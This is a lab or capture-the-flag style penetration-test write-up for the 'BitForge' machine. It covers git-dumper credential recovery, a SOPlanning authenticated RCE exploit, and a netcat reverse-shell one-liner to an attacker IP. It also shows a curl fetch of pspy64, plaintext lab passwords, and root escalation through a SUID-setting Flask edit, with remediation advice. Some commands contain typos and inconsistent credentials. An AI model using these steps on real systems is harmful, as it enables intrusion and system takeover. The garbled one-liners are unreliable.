# BitForge

## 1. Machine Information
* **Target IP:** `192.168.x.186`
* **OS:** Linux
* **Difficulty:** Intermediate
- **Attack Summary:** 
## 2. Initial Access

- **Vulnerability Explanation:**
  The compromise of `192.168.x.186` (`plan.bitforge.lab`) resulted from a chain of misconfigurations and unpatched software that enabled full horizontal and vertical access:
  * **Exposed Git Repository & Hardcoded Credentials:** Public access to `.git` allowed full repository reconstruction via `git-dumper`, exposing historical commit `18833b8` containing `db-config.php` with hardcoded MariaDB credentials (`BitForgeAdmin`). Committing secrets to version control leaves them in Git history even after deletion.
  * **Exposed Database & Default Credentials:** Network access to MariaDB allowed direct authentication and enumeration of the `soplanning` database and `planning_user` table, where the administrator account still used the default `admin` credential.
  * **Authenticated Remote Code Execution (SOPlanning):** The deployed Simple Online Planning instance was vulnerable to an authenticated RCE flaw (`php/webapps/52082.py`), turning valid application credentials into arbitrary command execution and a reverse shell.
  * **Cleartext Credentials in Process Execution:** Runtime process monitoring with `pspy64` exposed credentials for `jack` passed via command-line arguments or runtime processes, enabling SSH pivot access.

- **Vulnerability Fix:**
  * **Block `.git` Exposure & Purge Secret History:** Deny external requests to `/.git` and hidden files at the web server level, remove `.git` from production web roots, rotate `BitForgeAdmin` and any related passwords, and rewrite/purge Git history (for example, using `git filter-repo`) before enforcing secret scanning in CI/CD.
  * **Restrict Database Access & Enforce Strong Passwords:** Bind MariaDB to internal/trusted interfaces or firewall rules, enforce TLS instead of `--skip-ssl`, apply least-privilege grants, and replace the default `admin` password in SOPlanning with a unique, strong credential (plus MFA if supported).
  * **Patch SOPlanning & Harden Execution:** Upgrade Simple Online Planning to a patched release that addresses the authenticated RCE vulnerability, and restrict outbound egress/service permissions where practical.
  * **Eliminate Runtime Credential Leaks:** Stop passing passwords or secrets as CLI arguments or environment variables visible to local process listings; migrate scheduled jobs and services to secret managers, credential files with strict `0600` permissions, or key-based authentication.

- **Severity:** Critical

- **Steps to reproduce the attack:**
    Recursive content discovery on 192.168.x.186 (plan.bitforge.lab) exposed a .git repository, which was dumped to recover hardcoded MariaDB credentials (BitForgeAdmin) from commit 18833b8 (db-config.php) and extract the default admin password hash from the soplanning database's planning_user table. Using these credentials, an authenticated Remote Code Execution exploit for SOPlanning (php/webapps/52082.py) was executed to establish a reverse shell on the target host. Finally, process monitoring with pspy64 exposed cleartext credentials for jack, enabling SSH access to the target machine.

## 3. Service Enumeration

| IP Address | Ports Open |
| :--- | :--- |
| `192.168.x.186` | TCP: 22, 80, 3306 |

```bash
nmap -sV -sC -A -T4 --open -p- 192.168.x.186 -oN nmap-192.168.x.186.txt
```

```text
# Nmap 7.991 scan initiated Tue Nov  3 09:54:29 2026 as: /usr/lib/nmap/nmap --privileged -sV -sC -A -T4 --open -p- -oN nmap-192.168.x.186.txt 192.168.105.186
Nmap scan report for plan.bitforge.lab (192.168.105.186)
Host is up (0.055s latency).
Not shown: 65531 filtered tcp ports (no-response), 1 closed tcp port (reset)
Some closed ports may be reported as filtered due to --defeat-rst-ratelimit
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.5 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 f2:5a:a9:66:65:3e:d0:b8:9d:a5:16:8c:e8:16:37:e2 (ECDSA)
|_  256 9b:2d:1d:f8:13:74:ce:96:82:4e:19:35:f9:7e:1b:68 (ED25519)
80/tcp   open  http    Apache httpd
|_http-title: Did not follow redirect to www/index.php
|_http-server-header: Apache
3306/tcp open  mysql   MySQL 8.0.40-0ubuntu0.24.04.1
| ssl-cert: Subject: commonName=MySQL_Server_8.0.40_Auto_Generated_Server_Certificate
| Not valid before: 2025-01-15T14:38:11
|_Not valid after:  2035-01-13T14:38:11
|_ssl-date: TLS randomness does not represent time
| mysql-info: 
|   Protocol: 10
|   Version: 8.0.40-0ubuntu0.24.04.1
|   Thread ID: 15
|   Capabilities flags: 65535
|   Some Capabilities: Speaks41ProtocolNew, LongColumnFlag, SupportsCompression, ODBCClient, InteractiveClient, DontAllowDatabaseTableColumn, SupportsTransactions, IgnoreSigpipes, SupportsLoadDataLocal, FoundRows, IgnoreSpaceBeforeParenthesis, LongPassword, SwitchToSSLAfterHandshake, Support41Auth, Speaks41ProtocolOld, ConnectWithDatabase, SupportsAuthPlugins, SupportsMultipleResults, SupportsMultipleStatments
|   Status: Autocommit
|   Salt: #\x04\x05W93\x113v_%7I\x085\x06a\x0B3\x0F
|_  Auth Plugin Name: caching_sha2_password
Aggressive OS guesses: Linux 5.0 - 5.14 (98%), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3) (98%), Linux 4.15 - 5.19 (94%), Linux 2.6.32 - 3.13 (93%), Linux 5.14 - 6.8 (93%), OpenWrt 22.03 (Linux 5.10) (93%), Linux 3.10 - 4.11 (91%), Linux 5.0 (91%), Linux 6.18 (91%), Linux 3.2 - 4.14 (90%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 4 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 80/tcp)
HOP RTT      ADDRESS
1   53.28 ms 192.168.45.1
2   53.23 ms 192.168.45.254
3   53.52 ms 192.168.251.1
4   53.62 ms plan.bitforge.lab (192.168.105.186)

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Tue Nov  3 09:56:36 2026 -- 1 IP address (1 host up) scanned in 127.25 seconds
```

## 4. Initial Access - Simple Online Planning to RCE 

1. Performed recursive content discovery with dirsearch, exposing a .git directory that may leak source code or commit history:
    ```bash
    dirsearch -u http://192.168.x.186/ -e* --output-file dirsearch-80.txt -r
    ```
    ![dirsearch](./assets/1-dirsearch.png)
    ![dirsearch](./assets/2-dirsearch.png)

2. Used git-dumper to recursively download the repository into ./repo for offline source code and history inspection:
    ```bash
    git-dumper http://192.168.x.186/.git ./repo
    cd repo
    ```

3. Checked the commit log and ran git show 18833b8 on the previously removed db-config.php, leaking hardcoded database credentials (BitForgeAdmin / B1tForG3S0ftw4r3S0lutions)
    ``bash
    git log --oneline
    git show 18833b8
    ```
    ![git](./assets/3-git.png)

4. Using the recovered database credentials, authenticated directly to the MySQL service
    ```bash
    mysql -h 192.168.x.186 -u BitForgeAdmin -p'B1tForG3S0ftw4r3S0lutions' --skip-ssl
    ```
    ![4-connect-mysql](./assets/4-connect-mysql.png)

5. Enumeration of the `soplanning` (Simple Online Planning) database exposed its user table `planning_user`.
    ```bash
    show database;
    use soplanning;
    show table;
    ```
    ![5-soplanning](./assets/5-soplanning.png)

6. Inspecting planning_user exposed the admini's password hash, searching default Simple Online Planning credential `admin`:
    ```bash
    select * from planning_user\G
    ```
    ![admin hash](./assets/6-admin-hash.png)
    ![default password](./assets/7-default-pwd.png)

7. Searching Exploit-DB via searchsploit identified an authenticated RCE exploit for SOPlanning (php/webapps/52082.py):
    ```bash
    searchsploit Simple Online Planning
    searchsploit -m php/webapps/52082.py
    ```
    ![searchsploit](./assets/8-searchsploit.png)

8. Code execution succeeded,opening a Netcat listener and establishing a reverse shell back to the attacker machine:
    ```bash
    python3 52082.py -t 'http://plan.bitforge.lab/www' -u admin -p admin
    ```
    ```bash
    rlwrap nc -lvnp 3306
    ```
    ```bash
    rm/tmp/f;mkfifo/tmp/f;cat/tmp/fl/bin/sh -i 2>81|nc <Attacker-IP> 3306 >/tmp/f
    ```
    ![excute code](./assets/9-excute-code.png)

9. Successfully established a connection to the target machine:
    ![Connection established to target](./assets/10-target-connection.png)

10. Uploading and executing pspy64 on the target machine revealed a running process exposing credentials for the user jack (jack:j4ckForg3@445).
    ```bash
    curl -O http://<Atttcker-IP>/pspy64
    chmod +x pspy64
    ./pspy64
    ```
    ![pspy64](./assets/11-pspy64.png)

11. Using jack's account to log in to the target machine via SSH:
    ```bash
    sshpass -p 'j4cKF0rg3@445' ssh jack@192.168.x.186
    ```

12. Local.txt value:
    ```bash
    cat /home/jack/local.txt && whoami && id && hostname && ip addr show
    ```
    ![local.txt](./assets/12-local.png)

---

## 5. Privilege Escalation
- **Explanation:** 
    The `jack` account was able to escalate privileges to `root` due to insecure `sudo` privileges combined with weak file permissions on an application script. Running `sudo -l` showed permission to execute `/usr/bin/flask_password_changer`, which launches a Flask application from `/opt/password_change_app` where `jack` had write access to `app.py`. Modifying app.py to set the `SUID bit` on `/usr/bin/bash` and triggering it via sudo allowed invoking `/usr/bin/bash -p` with effective root privileges.

- **Vulnerability Fix:** 
    Remove or restrict the sudoers rule for `/usr/bin/flask_password_changer` (avoiding overly broad `NOPASSWD` rules on wrapper scripts), enforce strict `root:root` ownership and `0640/0600` permissions on `/opt/password_change_app/app.py` and its parent directory, and audit the system to restore standard permissions on `/usr/bin/bash` (removing any unintended SUID bit).

- **Severity:** Critical

- **Steps to reproduce the attack:** 
    `sudo -l` revealed that the `jack` account could execute `/usr/bin/flask_password_changer`, which launches a Flask application from `/opt/password_change_app` where `jack` had write access to `app.py`. Modifying `app.py` to set the SUID bit on `/usr/bin/bash` and running the wrapper via `sudo` enabled spawning a privileged root shell with `/usr/bin/bash -p` to retrieve `proof.txt`.

1. Listing the commands and privileges that the jack account is permitted to execute via sudo:
    ```bash
    sudo -l
    ```
    ![sudo -l](./assets/13-sudo-l.png)

2. Inspecting `/usr/bin/flask_password_changer` revealed that it changes into `/opt/password_change_app` and runs Flask. Checking the permissions of `/opt/password_change_app` showed that `jack` has write access to `app.py`:
    ```bash
    cat /usr/bin/flask_password_changer
    ls -al /opt/password_change_app
    ```
    ![file permission](./assets/14-file-permission.png)

3. Modifying app.py so that, when executed, it changes the permissions of /usr/bin/bash to allow any user to run Bash with root privileges:
    ```text
    from flask import Flask, render_template
    import os
    import stat

    app = Flask(__name__)

    @app.route("/")
    def home():
        return render_template("index.html")

    @app.route("/check")
    def check():
        path = "/usr/bin/bash"

        current_mode = os.stat(path).st_mode
        permissions = os.chmod(path, current_mode | stat.S_ISUID )

        return f"File permissions: {permissions}"


    if __name__ == "__main__":
        app.run(debug=False)
    ```
    ![app](./assets/15-app.png)

4. Execute `/usr/bin/flask_password_changer` via `sudo`
    ```bash
    sudo /usr/bin/flask_password_changer
    ```
    ![run-flask](./assets/16-run-flask.png)

5. Running Bash with root privileges:
    ```bash
    /usr/bin/bash -p
    ```

---

## 6. Post-Exploitation

Proof.txt value:
```bash
cat /root/proof.txt && whoami && hostname && ip addr show
```

![proof](./assets/17-proof.png)